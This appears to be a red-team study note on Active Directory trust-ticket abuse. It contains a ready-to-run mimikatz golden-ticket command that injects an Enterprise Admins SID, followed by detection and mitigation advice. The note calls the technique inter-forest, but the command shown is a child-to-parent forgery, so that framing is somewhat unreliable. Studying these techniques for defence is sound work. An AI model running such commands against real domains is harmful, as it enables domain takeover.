---
note_id: AD-7-02
title: "Inter-forest trust-ticket abuse"
type: technique
phase: hybrid
mitre: [T1482, T1558]
impact_tier: standard
state_modifying: false
tools: [mimikatz, impacket]
canvas_node_id: 9ace47f5e8d8
tags: [active-directory, technique, phase/hybrid, mitre/T1482, mitre/T1558]
---

# Inter-forest trust-ticket abuse

**MITRE:** `T1482 / T1558`  |  **Phase:** `hybrid`  |  **Tools:** `mimikatz`, `impacket`
> **Detection:** 4769 for a cross-realm TGS.

---

### Affected object / attribute
**Inter-realm trust key** (`trustedDomain` object / `krbtgt` of the trusted domain).

### Concept (deep)
With a **trust key**, forge a **referral/trust ticket** to impersonate a user from the trusted domain — cross-forest pivot.

### Commands
```plaintext
mimikatz # kerberos::golden /user:Administrator \
  /domain:child.corp.local /sid:S-1-5-21-CHILD \
  /sids:S-1-5-21-PARENT-519 \
  /krbtgt:<child_krbtgt> /ptt
```

### Detection
**4769 cross-realm** with SID filtering bypass; enable **SID filtering** (`Quarantine`) and rotate trust keys.

---

## Connections
- **Parent MOC:** [[07 - Cross-Forest, Hybrid & Cloud Pivot]]
- **Upstream / Prerequisites:** [[M6 - Domain Dominance]] *(trust key)*
- **Downstream / Next Steps:** [[Entra ID PRT pivoting]] *(forest pivot)*
- **Tools Used:** [[mimikatz]], [[impacket]]
- **Visual Map:** [[AD.canvas]]
